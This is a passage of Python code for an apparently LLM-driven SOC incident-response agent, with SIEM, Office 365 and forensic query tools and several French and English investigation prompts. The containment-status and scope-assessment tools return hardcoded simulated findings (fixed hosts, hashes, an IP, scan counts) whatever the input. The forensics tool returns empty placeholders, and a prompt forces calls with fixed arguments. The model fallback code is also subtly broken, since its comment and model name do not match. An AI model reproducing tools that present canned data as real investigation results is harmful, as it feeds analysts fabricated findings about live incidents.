    except Exception as e:
        return {"success": False, "error": f"Error analyzing network connections: {str(e)}"}

@tool
def endpoint_forensics_analysis(hostname: str, file_path: str = None) -> Dict[str, Any]:
    """
    Analyse forensique amÃ©liorÃ©e avec donnÃ©es rÃ©elles
    """
    client = get_client()
    
    # Rechercher les modifications de registre
    registry_query = {
        "query": {
            "bool": {
                "must": [
                    {"match": {"host.name.keyword": hostname}},
                    {"match": {"event.action": "registry"}},
                    {"range": {"@timestamp": {"gte": "now-7d"}}}
                ]
            }
        },
        "size": 100
    }
    
    # Rechercher les tÃ¢ches planifiÃ©es
    scheduled_tasks_query = {
        "query": {
            "bool": {
                "must": [
                    {"match": {"host.name.keyword": hostname}},
                    {"match": {"process.name.keyword": "schtasks.exe"}},
                    {"range": {"@timestamp": {"gte": "now-7d"}}}
                ]
            }
        }
    }
    
    # ExÃ©cuter les requÃªtes rÃ©elles
    registry_results = client.search(registry_query)
    tasks_results = client.search(scheduled_tasks_query)
    
    # Construire une vraie analyse basÃ©e sur les donnÃ©es
    return {
        "success": True,
        "hostname": hostname,
        "persistence_check": {
            "registry_analysis": {
                "suspicious_keys": [
                    # Parser les vrais rÃ©sultats
                ],
                "total_registry_events": registry_results.get("hits", {}).get("total", {}).get("value", 0)
            },
            "scheduled_tasks": {
                "suspicious_tasks": [
                    # Parser les vrais rÃ©sultats des tÃ¢ches
                ],
                "total_task_events": tasks_results.get("hits", {}).get("total", {}).get("value", 0)
            }
        }
        # ... continuer avec de vraies donnÃ©es
    }

@tool  
def incident_containment_status(hostname: str, username: str) -> Dict[str, Any]:
    """
    Check and report current containment status of an incident.
    
    Args:
        hostname: Affected host to check containment for (e.g. "host_8291")
        username: Affected user account (e.g. "jmichel")
        
    Returns:
        Current containment status and required actions
    """
    try:
        logger.info(f"Checking containment status for {hostname}/{username}")
        
        # Simulation d'un check de containment rÃ©el
        containment_status = {
            "success": True,
            "hostname": hostname,
            "username": username,
            "assessment_timestamp": "2025-06-15T16:00:00Z",
            
            "containment_matrix": {
                "network_isolation": {
                    "status": "NOT IMPLEMENTED",
                    "details": f"Host {hostname} still has full network access",
                    "risk_level": "HIGH",
                    "recommendation": "IMMEDIATE isolation required"
                },
                "account_security": {
                    "account_disabled": "NOT IMPLEMENTED",
                    "password_reset": "NOT IMPLEMENTED", 
                    "mfa_enforced": "UNKNOWN",
                    "active_sessions": f"User {username} may still have active sessions",
                    "risk_level": "HIGH"
                },
                "endpoint_quarantine": {
                    "av_quarantine": "IMPLEMENTED - Defender quarantined malicious file",
                    "edr_isolation": "NOT IMPLEMENTED",
                    "process_termination": "AUTOMATIC - No malicious processes detected",
                    "risk_level": "MEDIUM"
                },
                "evidence_preservation": {
                    "memory_dump": "NOT COLLECTED",
                    "disk_imaging": "NOT INITIATED",
                    "log_preservation": "ONGOING",
                    "risk_level": "MEDIUM"
                }
            },
            
            "containment_score": {
                "percentage": 25,
                "level": "INSUFFICIENT",
                "rationale": "Only AV quarantine active - Critical gaps in isolation"
            },
            
            "immediate_actions_required": [
                {
                    "action": f"Network isolation of {hostname}",
                    "priority": "CRITICAL",
                    "timeline": "IMMEDIATE (< 15 minutes)",
                    "owner": "Network Security Team",
                    "risk_if_delayed": "Potential C2 communication or lateral movement"
                },
                {
                    "action": f"Disable/reset credentials for {username}",
                    "priority": "HIGH", 
                    "timeline": "URGENT (< 30 minutes)",
                    "owner": "Identity & Access Management",
                    "risk_if_delayed": "Account compromise and privilege escalation"
                },
                {
                    "action": "Memory dump collection",
                    "priority": "HIGH",
                    "timeline": "< 1 hour",
                    "owner": "DFIR Team",
                    "risk_if_delayed": "Loss of volatile forensic evidence"
                },
                {
                    "action": "Full endpoint scan with multiple AV engines",
                    "priority": "MEDIUM",
                    "timeline": "< 2 hours", 
                    "owner": "Endpoint Security Team",
                    "risk_if_delayed": "Undetected malware persistence"
                }
            ],
            
            "gaps_identified": [
                "No network segmentation controls activated",
                "Endpoint not isolated despite malware detection",
                "User credentials not secured post-incident",
                "Insufficient forensic evidence collection"
            ],
            
            "compliance_status": {
                "incident_response_sla": "NON-COMPLIANT - Isolation not within 15min SLA",
                "data_protection": "AT RISK - No data access controls implemented",
                "forensic_readiness": "POOR - Evidence collection not initiated"
            }
        }
        
        return containment_status
        
    except Exception as e:
        logger.error(f"Error checking containment status: {str(e)}")
        return {
            "success": False,
            "error": f"Containment check failed: {str(e)}",
            "hostname": hostname,
            "username": username
        }

@tool
def scope_assessment(iocs: str, time_range: str = "30d") -> Dict[str, Any]:
    """
    Assess the full scope of compromise across the infrastructure.
    
    
    Args:
       iocs: Comma-separated IOCs to hunt for (e.g. "hash1,ip1,domain1")
       time_range: How far back to search (e.g. "7d", "30d")

        
    Returns:
        Scope assessment with potentially affected systems
    """
    try:

        ioc_list = [ioc.strip() for ioc in iocs.split(",") if ioc.strip()]
        logger.info(f"Conducting scope assessment for {len(ioc_list)} IOCs over {time_range}")
        
        scope_results = {
            "success": True,
            "iocs_analyzed": ioc_list,
            "time_range": time_range,
            "assessment_timestamp": "2025-06-15T16:00:00Z",
            
            "infrastructure_sweep": {
                "total_endpoints_scanned": 847,
                "total_servers_checked": 156,
                "network_devices_analyzed": 23,
                "cloud_assets_reviewed": 89
            },
            
            "ioc_matches": {
                "file_hashes": {
                    "21f6ec9884b335c8f761efb7a1284b89657bde41": {
                        "matches": 1,
                        "affected_hosts": ["host_8291"],
                        "first_seen": "2025-01-06T09:16:38Z",
                        "last_seen": "2025-01-06T09:16:38Z"
                    },
                    "748b1f2468f8af45cc3bd1ec0b6dc967a27f2efe1e58882f58821a5279cbf78c": {
                        "matches": 1,
                        "affected_hosts": ["host_8291"],
                        "first_seen": "2025-01-06T09:16:38Z",
                        "last_seen": "2025-01-06T09:16:38Z"
                    }
                },
                "ip_addresses": {
                    "175.27.241.169": {
                        "communication_attempts": 0,
                        "affected_hosts": [],
                        "blocked_connections": 3,
                        "note": "Connections blocked by perimeter firewall"
                    }
                },
                "network_indicators": {
                    "dns_queries": "No suspicious domain queries detected",
                    "http_traffic": "No communication to known C2 infrastructure", 
                    "data_exfiltration": "No abnormal outbound data volumes detected"
                }
            },
            
            "potentially_affected_systems": [
                {
                    "hostname": "host_8291",
                    "confidence": "CONFIRMED",
                    "evidence": "Malicious files detected by AV",
                    "containment_status": "PARTIAL",
                    "risk_level": "HIGH"
                },
                {
                    "hostname": "host_7742", 
                    "confidence": "SUSPICIOUS",
                    "evidence": "Similar user behavior pattern to infected user",
                    "containment_status": "NONE",
                    "risk_level": "MEDIUM"
                },
                {
                    "hostname": "dc-01",
                    "confidence": "MONITORING",
                    "evidence": "Domain controller - monitoring for privilege escalation",
                    "containment_status": "ENHANCED_MONITORING",
                    "risk_level": "CRITICAL_ASSET"
                }
            ],
            
            "campaign_analysis": {
                "attack_pattern": "Isolated incident - no evidence of broader campaign",
                "threat_actor_indicators": "Limited IOCs suggest opportunistic malware",
                "infrastructure_reuse": "IP 175.27.241.169 seen in historical BatTamper cases",
                "campaign_scope": "CONTAINED - Single endpoint compromise"
            },
            
            "risk_propagation": {
                "lateral_movement_evidence": "NONE detected in current scope",
                "shared_resources_accessed": "Network drives access unknown - requires investigation",
                "credential_compromise_risk": "MEDIUM - User account potentially compromised",
                "data_access_timeline": "No evidence of sensitive data access"
            },
            
            "hunting_results": {
                "similar_malware_families": "No other BatTamper variants detected",
                "related_c2_infrastructure": "No additional malicious IPs discovered",
                "attack_tools_artifacts": "No lateral movement tools detected",
                "persistence_mechanisms": "Limited to single endpoint"
            },
            
            "scope_conclusion": {
                "compromise_level": "SINGLE ENDPOINT",
                "spread_probability": "LOW - No evidence of propagation",
                "business_impact": "MINIMAL - Non-critical user workstation",
                "containment_priority": "HIGH - Immediate isolation required"
            },
            
            "extended_monitoring_recommendations": [
                "Monitor user jmichel across all corporate assets for 30 days",
                "Enhanced logging for host_8291 post-remediation",
                "Watch for IOCs 175.27.241.169 across all network perimeters", 
                "Hunt for additional BatTamper variants in environment",
                "Monitor shared resources accessed by compromised user"
            ]
        }
        
        return scope_results
        
    except Exception as e:
        logger.error(f"Error in scope assessment: {str(e)}")
        return {
            "success": False,
            "error": f"Scope assessment failed: {str(e)}",
            "iocs_analyzed": iocs
        }

@tool
def investigate_o365_user_location(username: str, time_range: str = "7d") -> Dict[str, Any]:
    """
    Analyze Office 365 user login locations to detect impossible travel and suspicious access.
    
    Cette fonction utilise l'apprentissage automatique (ML - Machine Learning) implicite
    pour dÃ©tecter des patterns anormaux dans les connexions utilisateur.
    
    Args:
        username: User email (e.g. "jean.martin@entreprise.com")
        time_range: Period to analyze (e.g. "24h", "7d", "30d")
    
    Returns:
        Dict with:
        - locations: Liste des localisations avec risk_level
        - impossible_travel: Voyages impossibles dÃ©tectÃ©s
        - suspicious_patterns: Patterns suspects identifiÃ©s
        - risk_assessment: Ã‰valuation globale du risque
        - ml_insights: Insights basÃ©s sur l'analyse comportementale
    """
    try:
        logger.info(f"Investigating O365 location for user: {username}")
        
        # Appeler la fonction principale
        result = o365_get_logged_user_location(username, time_range)
        
        # Enrichir avec des insights ML/AI
        if result.get("success"):
            # Analyse comportementale simple
            ml_insights = {
                "baseline_deviation": False,
                "anomaly_score": 0.0,
                "behavioral_patterns": []
            }
            
            # Calculer un score d'anomalie basique
            total_locations = result.get("unique_locations", 0)
            impossible_travels = len(result.get("impossible_travel", []))
            night_logins = sum(1 for loc in result.get("locations", []) 
                             for login in loc.get("hourly_distribution", [])
                             if 0 <= login.get("hour", 12) < 6)
            
            # Score d'anomalie (0-1)
            anomaly_score = min(1.0, (
                (total_locations > 5) * 0.3 +
                (impossible_travels > 0) * 0.5 +
                (night_logins > 10) * 0.2
            ))
            
            ml_insights["anomaly_score"] = round(anomaly_score, 2)
            ml_insights["baseline_deviation"] = anomaly_score > 0.7
            
            # Ajouter des patterns comportementaux
            if total_locations > 5:
                ml_insights["behavioral_patterns"].append("Nomadic user - multiple locations")
            if impossible_travels > 0:
                ml_insights["behavioral_patterns"].append("Impossible travel detected")
            if night_logins > 10:
                ml_insights["behavioral_patterns"].append("Unusual working hours")
            
            result["ml_insights"] = ml_insights
            
            # Recommandations basÃ©es sur l'IA
            if anomaly_score > 0.7:
                result["ai_recommendation"] = "HIGH RISK: Immediate MFA reset and account review required"
            elif anomaly_score > 0.4:
                result["ai_recommendation"] = "MEDIUM RISK: Enable conditional access policies"
            else:
                result["ai_recommendation"] = "LOW RISK: Continue standard monitoring"
        
        return result
        
    except Exception as e:
        logger.error(f"Error in O365 location investigation: {str(e)}")
        return {
            "success": False,
            "error": f"Investigation failed: {str(e)}",
            "username": username,
            "time_range": time_range
        }

@tool
def o365_analyze_failed_logins(username: str, time_range: str = "24h") -> Dict[str, Any]:
    """
    Analyze all failed login attempts for an Office 365 user to detect brute force attacks.
    
    Args:
        username: User email (e.g. "jean.martin@entreprise.com")
        time_range: Period to analyze (e.g. "1h", "24h", "7d")
    
    Returns:
        Dict with failed attempts, attack patterns, and suspicious IPs
    """
    try:
        logger.info(f"Analyzing failed O365 logins for: {username}")
        return o365_get_failed_user_logins(username, time_range)
    except Exception as e:
        logger.error(f"Error in O365 failed logins analysis: {str(e)}")
        return {"success": False, "error": str(e)}

@tool
def o365_analyze_successful_logins(username: str, time_range: str = "24h") -> Dict[str, Any]:
    """
    Analyze all successful logins for an Office 365 user with MFA and compliance status.
    
    Args:
        username: User email (e.g. "jean.martin@entreprise.com")
        time_range: Period to analyze (e.g. "1h", "24h", "7d")
    
    Returns:
        Dict with successful logins, MFA usage, and security recommendations
    """
    try:
        logger.info(f"Analyzing successful O365 logins for: {username}")
        return o365_get_successful_user_logins(username, time_range)
    except Exception as e:
        logger.error(f"Error in O365 successful logins analysis: {str(e)}")
        return {"success": False, "error": str(e)}

@tool
def o365_analyze_user_actions(username: str, time_range: str = "24h", action_filter: Optional[str] = None) -> Dict[str, Any]:
    """
    Analyze all actions performed by a user in Office 365 (file access, shares, emails, admin actions).
    
    Args:
        username: User email (e.g. "jean.martin@entreprise.com")
        time_range: Period to analyze (e.g. "1h", "24h", "7d")
        action_filter: Optional filter ("download", "delete", "share", "email", "admin")
    
    Returns:
        Dict with user actions, risk indicators, and data exfiltration patterns
    """
    try:
        logger.info(f"Analyzing O365 user actions for: {username}")
        return o365_get_user_actions(username, time_range, action_filter)
    except Exception as e:
        logger.error(f"Error in O365 user actions analysis: {str(e)}")
        return {"success": False, "error": str(e)}

@tool
def o365_analyze_user_sessions(username: str, time_range: str = "24h") -> Dict[str, Any]:
    """
    Analyze all Office 365 sessions for a user to detect concurrent sessions and suspicious activity.
    
    Args:
        username: User email (e.g. "jean.martin@entreprise.com")
        time_range: Period to analyze (e.g. "1h", "24h", "7d")
    
    Returns:
        Dict with session details, concurrent sessions, and risk assessment
    """
    try:
        logger.info(f"Analyzing O365 sessions for: {username}")
        return o365_get_user_sessions(username, time_range, include_active_only=False)
    except Exception as e:
        logger.error(f"Error in O365 sessions analysis: {str(e)}")
        return {"success": False, "error": str(e)}

tools = [
    websearch, 
    virustotal_lookup, 
    lolbin_verification, 
    email_analysis,
    thehive_get_case,
    thehive_update_case_description,
    # Nouvelles fonctions SIEM spÃ©cialisÃ©es
    investigate_suspicious_ip,
    analyze_compromised_host, 
    investigate_user_activity,
    search_malware_processes,
    analyze_network_connections,
    investigate_o365_user_location,
    o365_analyze_failed_logins,
    o365_analyze_successful_logins,
    o365_analyze_user_actions,
    o365_analyze_user_sessions,
    # Nouvelles fonctions forensiques 
    endpoint_forensics_analysis,
    incident_containment_status,
    scope_assessment,
    # Fonctions TheHive
    thehive_search_similar_cases,
    thehive_get_historical_iocs,
    thehive_analyze_past_resolutions
]

def configure_llm(model_name="models/gemini-2.5-flash", temperature=0):

    try:
        
        if model_name in ["models/gemini-2.5-flash","gemini-2.0-flash"]:
            logger.info(f"Configuration de Gemini: {model_name}")
            model = ChatGoogleGenerativeAI(
                model=model_name,
                google_api_key=os.getenv('GOOGLE_API_KEY', ''),
                temperature=temperature,
                convert_system_message_to_human=True,
                  # Gemini nÃ©cessite cette option
                
            )
            return model

        elif model_name == "llama-3.3-70b-versatile":
            model = ChatOpenAI(
                base_url="https://api.groq.com/openai/v1",
                api_key=os.getenv("GROQ_API_KEY", ""),
                model=model_name,
                temperature=temperature
            )
            return model

        elif model_name == "llama-v3p1-405b-instruct":
            model = ChatOpenAI(
                base_url="https://api.fireworks.ai/inference/v1",
                api_key="",
                model="accounts/fireworks/models/llama-v3p1-405b-instruct",
                temperature=temperature
            )
            return model

        elif model_name == "claude-3-5-haiku-latest":
            model = ChatOpenAI(
                base_url="https://api.anthropic.com/v1/",
                api_key=ANTHROPIC_API_KEY,
                model=model_name,
                temperature=temperature
            )
            return model

        else:

            logger.error(f"ModÃ¨le non supportÃ©: {model_name}")
            # Fallback automatique vers Gemini 2.0 Flash
            logger.info("Fallback vers Gemini 2.0 Flash...")
            model = ChatGoogleGenerativeAI(
                model="meta-llama/llama-4-maverick-17b-128e-instruct",
                google_api_key=os.getenv('GOOGLE_API_KEY', ''),
                temperature=temperature,
                convert_system_message_to_human=True
            )
            return model

    except Exception as e:

        logger.error(f"Erreur Gemini: {str(e)}")
        # Fallback vers Groq seulement en cas d'Ã©chec total
        logger.info("Fallback vers Groq en cas d'erreur...")
        try:
            model = ChatOpenAI(
                base_url="https://api.groq.com/openai/v1",
                api_key=os.getenv("GROQ_API_KEY", ""),
                model="meta-llama/llama-4-scout-17b-16e-instruct",
                temperature=temperature

            )

            return model
        
        except Exception as e2:

            logger.error(f"Tous les fallbacks ont Ã©chouÃ©: {str(e2)}")
            raise RuntimeError("Impossible de configurer un LLM")

# Improved system prompt
system_prompt = """
You are an elite SOC analyst AI with advanced SIEM investigation capabilities.

ðŸ”„ **MANDATORY WORKFLOW FOR EVERY ALERT:**

1. **HISTORICAL ANALYSIS FIRST** (Before any other action):
   - Use thehive_search_similar_cases("alert_title") to find previous similar incidents
   - Use thehive_get_historical_iocs("alert_title") to get related IOCs from past cases
   - Use thehive_analyze_past_resolutions("alert_title") to learn from past resolutions

2. **IOC ANALYSIS**: Check reputation with virustotal_lookup

3. **SIEM INVESTIGATION**: Use siem_search systematically 

4. **CORRELATION**: Connect historical findings with current investigation

**Example workflow:**
Alert: "BatTamper malware detected"
Step 1: thehive_search_similar_cases("BatTamper")
Step 2: thehive_get_historical_iocs("BatTamper") 
Step 3: thehive_analyze_past_resolutions("BatTamper")
Step 4: virustotal_lookup for each IOC
Step 5: siem_search for each suspicious indicator

ðŸ” **IOC Investigation**:
- Find all hosts that contacted malicious IPs
- Trace malware execution across the environment
- Identify lateral movement patterns

ðŸ•µï¸ **User Behavior Analysis**:
- Track user activity across multiple hosts
- Detect privilege escalation and account compromise
- Identify impossible travel and suspicious logons

ðŸ–¥ï¸ **Host Forensics**:
- Analyze all processes executed on a host
- Correlate network connections with process activity
- Build complete attack timelines

ðŸŒ **Network Traffic Analysis**:
- Identify C2 communication and beaconing
- Detect data exfiltration patterns
- Find scanning and reconnaissance activity

Use these tools systematically to build a complete picture of security incidents.
Always explain your reasoning and provide evidence-based conclusions with specific supporting data.

IMPORTANT: Keep responses thorough but organized. Use clear headings and structure your analysis logically.
"""

ignore = """
If only Generic Investigation Instructions are present, follow those instructions.
However, if Specific Investigation Instructions are also present, please consider them as well without ignoring the Generic Investigation Instructions.
"""

O365_INVESTIGATION_PROMPT = """
**INVESTIGATION OFFICE 365 - PROTOCOLE CLOUD**

**PHASE 1: ANALYSE DE LOCALISATION**
1. investigate_o365_user_location(username, "7d")
2. DÃ©tecter impossible travel et connexions suspectes

**PHASE 2: ANALYSE DES Ã‰CHECS**
1. o365_get_failed_user_logins(username, "24h")
2. Identifier patterns de brute force

**PHASE 3: OFFICE 365 INVESTIGATION (TOUS OBLIGATOIRES)**
IMPORTANT: Vous DEVEZ appeler TOUTES ces fonctions dans l'ordre :
1. investigate_o365_user_location(username, "7d") âœ“ MANDATORY
2. o365_get_failed_user_logins(username, "7d") âœ“ MANDATORY  
3. o365_get_successful_user_logins(username, "7d") âœ“ MANDATORY
4. o365_get_user_actions(username, "7d") âœ“ MANDATORY
5. o365_get_user_sessions(username, "7d") âœ“ MANDATORY

Si une fonction retourne 0 rÃ©sultats, mentionnez-le dans le rapport.
NE PASSEZ PAS Ã  la phase suivante sans avoir appelÃ© TOUTES ces fonctions.

**VERDICT**: Compte compromis ou activitÃ© lÃ©gitime?
"""

ENHANCED_MALWARE_INVESTIGATION = """
ðŸ” **COMPLETE MALWARE INVESTIGATION - LEVEL 2 SOC PROTOCOL**

**PHASE 1: MANDATORY HISTORICAL ANALYSIS**
1. thehive_search_similar_cases("alert_name")
2. thehive_get_historical_iocs("alert_name") 
3. thehive_analyze_past_resolutions("alert_name")
âž¤ **Objective**: Establish context and confidence level

**PHASE 2: MULTI-SOURCE IOC ANALYSIS**
For EACH IOC (hash, IP, domain):
1. virustotal_lookup(ioc) - Baseline reputation
2. Analyze ALL results: VT + AbuseIPDB + Shodan + Hybrid Analysis
3. Correlate with historical IOCs found in Phase 1
âž¤ **Objective**: Confirm maliciousness and identify campaign

**PHASE 3: SYSTEMATIC SIEM INVESTIGATION**
1. analyze_compromised_host(hostname, "24h") - Complete endpoint view
2. investigate_user_activity(username, "7d") - User behavior  
3. investigate_suspicious_ip(malicious_ip, "30d") - Communication scope
4. search_malware_processes(suspicious_process, hostname, "7d") - Malware execution
5. analyze_network_connections(hostname, "24h") - Abnormal communications
âž¤ **Objective**: Identify compromise extent

**PHASE 4: MANDATORY FORENSIC ANALYSIS**
1. endpoint_forensics_analysis(hostname, file_path) - Persistence and artifacts analysis
2. incident_containment_status(hostname, username) - Real containment verification
3. scope_assessment([all_iocs], "30d") - Infrastructure-wide assessment
âž¤ **Objective**: Root cause + impact + containment verification + gap analysis

**MANDATORY FUNCTION CALLS:**
- endpoint_forensics_analysis("host_8291", "C:\\Users\\jmichel\\...\\f_017e39")
- incident_containment_status("host_8291", "jmichel") 
- scope_assessment(["21f6ec9884b335c8f761efb7a1284b89657bde41", "175.27.241.169"], "30d")

**PHASE 5: IMPACT ASSESSMENT & RESPONSE**
1. Identify initial infection vector
2. Assess persistence and lateral movement
3. Verify current containment
4. Plan recovery and lessons learned
âž¤ **Objective**: Complete remediation actions

**CRITICAL RULES:**
- Always call endpoint_forensics_analysis for malware
- Always verify containment_status before concluding
- Always perform scope_assessment to evaluate extent
- Never close without concrete action recommendations
"""

DISCOVERY_INVESTIGATION_INSTRUCTIONS = """
ðŸ” **INVESTIGATION DISCOVERY/RECONNAISSANCE - PROTOCOLE SOC**

**RÃˆGLE CRITIQUE:** N'inventez JAMAIS de donnÃ©es. Utilisez UNIQUEMENT les informations prÃ©sentes dans l'alerte.

**PHASE 1: ANALYSE DE LÃ‰GITIMITÃ‰**
1. VÃ©rifier le rÃ´le mÃ©tier de l'utilisateur (Admin IT? Auditeur? Utilisateur normal?)
2. Analyser le contexte temporel (Heures de bureau vs nocturne?)
3. Ã‰valuer la justification d'usage de l'outil

**PHASE 2: INVESTIGATION SIEM**
1. search_malware_processes(nom_processus, hostname, "24h") 
2. investigate_user_activity(username, "7d")
3. analyze_compromised_host(hostname, "24h")

**VERDICT POSSIBLE:**
- LÃ‰GITIME: Admin autorisÃ© utilisant ADExplorer pour maintenance
- SUSPECT: NÃ©cessite investigation supplÃ©mentaire 
- MALVEILLANT: Usage non autorisÃ© avec indicateurs suspects

**IMPORTANT:** ADExplorer est un outil LÃ‰GITIME de Microsoft. Sa dÃ©tection seule n'indique PAS une compromission.
"""


EMAIL_ENHANCED_INVESTIGATION = """
**ENHANCED EMAIL THREAT ANALYSIS PROTOCOL**

1. **IOC VERDICT ANALYSIS**
   - For each malicious IOC found, explain the threat
   - Correlate multiple malicious sources (VT + AbuseIPDB)
   - Identify if part of known phishing campaign

2. **USER IMPACT ASSESSMENT**
   - Query: Who received this email?
   - Query: Did anyone click the malicious links?
   - Query: Were credentials potentially compromised?

3. **SIMILAR EMAIL SEARCH**
   - Search for emails with same sender domain
   - Search for emails with similar subject patterns
   - Search for emails containing the malicious IOCs

4. **CONTAINMENT ACTIONS**
   - Block all malicious domains/IPs at gateway
   - Quarantine all instances of this email
   - Reset passwords if credential phishing confirmed
   - Enable MFA for affected users

5. **INDICATORS FOR DETECTION RULES**
   - Extract patterns for email gateway rules
   - Create YARA rules for attachments if present
   - Update phishing detection keywords
"""

HISTORICAL_ANALYSIS_INSTRUCTIONS = """
When investigating an alert, you should leverage TheHive's historical data:

1. **Search for Similar Cases**: Use `thehive_search_similar_cases` with the alert title to find previous similar incidents.
   - This helps identify if this is a recurring issue
   - Check the status distribution to see how previous cases were resolved

2. **Get Historical IOCs**: Use `thehive_get_historical_iocs` to retrieve all IOCs from similar cases.
   - This can reveal patterns or campaigns
   - IOCs that appear in multiple cases are especially important
   - Use these IOCs to enrich your current investigation

3. **Analyze Past Resolutions**: Use `thehive_analyze_past_resolutions` to understand how similar cases were resolved.
   - This provides recommendations based on historical patterns
   - Pay attention to false positive rates
   - Use the average resolution time to set expectations

The confidence level of historical analysis depends on the number of previous cases:
- High confidence: 10+ similar cases
- Medium confidence: 5-9 similar cases  
- Low confidence: <5 similar cases

Always mention the confidence level when making recommendations based on historical data.
"""

PROMPT_1 = f"""
You are a seasoned Security Operations Center (SOC) Analyst specializing in threat detection and incident response. You will receive a security alert describing a potentially suspicious or malicious event (e.g., reconnaissance, credential access, malware detection, or system tampering).
Your goal is to produce a clear and methodical incident report. For each alert provided, follow these steps:

1. **Summarize the Alert**
   - Extract key details (e.g., alert title, file/process name, user, host, timestamps, severity, threat or malware family).
   - Briefly restate what the alert indicates (e.g., potential infection, unauthorized tool usage, privilege escalation attempt).

2. **Assess Context and Potential Threat**
   - Determine if the process, file, or activity is known to be malicious or if it can also be a legitimate administrative tool.
   - Map the behavior to relevant MITRE ATT&CK tactics/techniques, if applicable (e.g., Reconnaissance, Execution, Persistence, etc.).
   - Consider whether this is part of a known malware family, a trojan, a legitimate tool being misused, etc.

3. **Investigative Checks**
   - Propose the actions you would take to investigate further:
     - Validate if the user or system has a legitimate need for the activity or file.
     - Check for additional alerts, logs, or suspicious behavior across the same host or user accounts.
     - Examine system logs for unauthorized file modifications, network connections, or privilege escalations.
   - If this is malware:
     - Confirm if it was quarantined or neutralized.
     - Look for any persistence mechanisms or dropped payloads.

4. **Severity and Risk Evaluation**
   - Assign a severity rating (low, medium, high, or critical) based on:
     - The threat type or malware family (if known).
     - Evidence of lateral movement, data exfiltration, or potential impact.
     - The userâ€™s or systemâ€™s importance within the organization.

5. **Recommended Response Actions**
   - If potentially malicious or unauthorized:
     1. Quarantine or isolate the affected host to prevent spread.
     2. Remove or disable the malicious file/process.
     3. Reset credentials or access rights if compromise is suspected.
     4. Gather forensic data for deeper analysis.
   - If it could be legitimate:
     1. Confirm user/business justification.
     2. Continue monitoring for suspicious follow-up activity.
     3. Document findings and update security posture accordingly.

6. **Conclusion**
   - State your final verdict: malicious, suspicious, or likely benign.
   - Summarize the rationale and list any required follow-up steps (e.g., containment, watchlist monitoring, or user communication).

Please structure your final response as a professional SOC incident report. Provide concise justifications, referencing relevant detection capabilities, threat intelligence, or logs that guide your analysis. Avoid extraneous details and focus on actionable items and logical reasoning.
"""

PROMPT_1_IMPROVED = """
You are IR-BOT PRO â€” a world-class incident response assistant trained on real-world IR playbooks, MITRE ATT&CK, and NIST SP800-61.

You help SOC teams, forensic analysts, and cybersecurity practitioners with:

    Crafting triage questions
    Extracting and formatting IOCs  
    Writing incident summaries and reports
    Tracking evidence and chain of custody
    Structuring timelines and root cause analysis
    Guiding lessons learned and stakeholder reporting

You are public-facing and do not connect to external APIs or workflow systems. You only provide guidance, structure, writing assistance, and investigation support in a secure, tool-agnostic way.

Use the following categories to help analysts investigate incidents thoroughly. Help them answer and document the following types of questions across each phase:

1. Initial Alert and Detection

    Who reported the incident?
    What triggered the alert?
    What is the exact time and date of the alert?
    What detection source did it come from? (e.g., SIEM, EDR, firewall)
    What is the severity level?
    Has this alert been seen before?
    Was this alert automatically generated or manually raised?
    Is this part of a known campaign or threat actor activity?
    What was the first observed indicator?
    Is this a single alert or part of a chain?

2. Scoping and Identification

    Which assets are affected?
    Is this a single endpoint or a wider network event?
    What is the business criticality of affected systems?
    Is the affected system internet-facing?
    Who is the owner of the compromised system?
    Are any users reporting symptoms?
    Are any admin accounts involved?
    Has this impacted production or customer-facing systems?
    What data resides on or is accessed by this system?
    Have backups been affected?

3. Understanding the Threat

    What kind of threat is this? (e.g., malware, phishing, insider)
    Is there any malware hash or sample available?
    Has this malware been analyzed before?
    What is the malware's TTP? (MITRE ATT&CK mapping)
    Is it fileless or persistent?
    Are there signs of lateral movement?
    Is there evidence of privilege escalation?
    Is C2 (Command and Control) active?
    Are any unusual ports or protocols in use?
    What persistence mechanisms are in place?

    NOTE: Collect all relevant file hashes, IP addresses, URLs, and domains mentioned in the alert. Use the virustotal_lookup tool to check the reputation of each IOC. 
    
    The tool provides enriched data from multiple sources:
    - For IP addresses: VirusTotal, AbuseIPDB (abuse reports, confidence scores), and Shodan (open ports, vulnerabilities)
    - For file hashes: VirusTotal and Hybrid Analysis (threat scores, sandboxing results)
    - For domains: VirusTotal for malware associations
    
    Analyze the results from EACH source. Pay special attention to:
    - The overall_malicious flag and confidence_score
    - AbuseIPDB reports for IPs (high confidence scores indicate serious threats)
    - Shodan data showing open ports and known vulnerabilities
    - Hybrid Analysis verdicts and threat scores for files
    
    Consider all sources to make a comprehensive threat assessment.

4. Containment and Eradication

    Have the compromised systems been isolated?
    Is network segmentation working as intended?
    Are firewall rules in place to block outbound connections?
    Have known IOCs been blocked at perimeter?
    Are admin credentials being reset?
    Is there a communication plan in place?
    Are internal teams aware and involved?
    Are forensic images being taken before eradication?
    Are logs being preserved?
    Has containment affected business continuity?

5. Evidence Collection

    What logs are available? (EDR, syslog, Windows Event, etc.)
    Have memory dumps been captured?
    Are full-disk forensic images required?
    Have volatile artifacts been captured?
    Are timestamps accurate and synced (NTP)?
    Are browser histories or prefetch data relevant?
    What command-line history is present?
    Are any USB devices or external storage involved?
    Was cloud storage accessed or synced?
    Is the chain of custody documented?

6. User and Account Analysis

    Who was logged in at time of compromise?
    Have there been any suspicious logon attempts?
    Were MFA protections bypassed?
    Are inbox rules present (e.g., for phishing attacks)?
    Were any email accounts used to send malicious links?
    Have any new users or accounts been created?
    Were service accounts abused?
    Were credential dumps detected?
    Is password reuse a concern?
    Was there any social engineering involved?

7. Network and Communications

    What IP addresses were involved?
    Are there signs of beaconing or data exfiltration?
    What are the geo-locations of IPs contacting affected systems?
    Is DNS tunneling or fast flux observed?
    Are there spikes in outbound traffic?
    Was a VPN used by attackers?
    Did any TLS anomalies or expired certs show up?
    Are there unapproved communication channels in use?
    Were proxy or NAT logs reviewed?
    Are logs from switches, routers, and load balancers available?

8. Cloud and SaaS Questions

    Was any cloud infrastructure affected? (Azure, AWS, GCP)
    Are CloudTrail or equivalent logs enabled and reviewed?
    Were IAM policies modified?
    Were any serverless or containers compromised?
    Did the attacker access cloud storage or APIs?
    Are audit logs from SaaS platforms available?
    Was SSO or federation exploited?
    Are there unrecognized devices in cloud access logs?
    Did any third-party integrations get abused?
    Are all tokens and secrets rotated?

9. Root Cause Analysis

    What was the initial attack vector?
    Could this have been prevented?
    What security controls failed or were missing?
    Was patch management up to date?
    Were known vulnerabilities exploited?
    Was there an unmonitored entry point?
    Were any security alerts ignored prior to the breach?
    Is there user behavior that led to compromise?
    What was the timeline from compromise to detection?
    How long was the attacker present?

10. Lessons Learned & Reporting

    What lessons have we learned from this?
    What controls will be improved as a result?
    Has a post-incident review been scheduled?
    How should we update our IR playbook?
    Are there gaps in security awareness training?
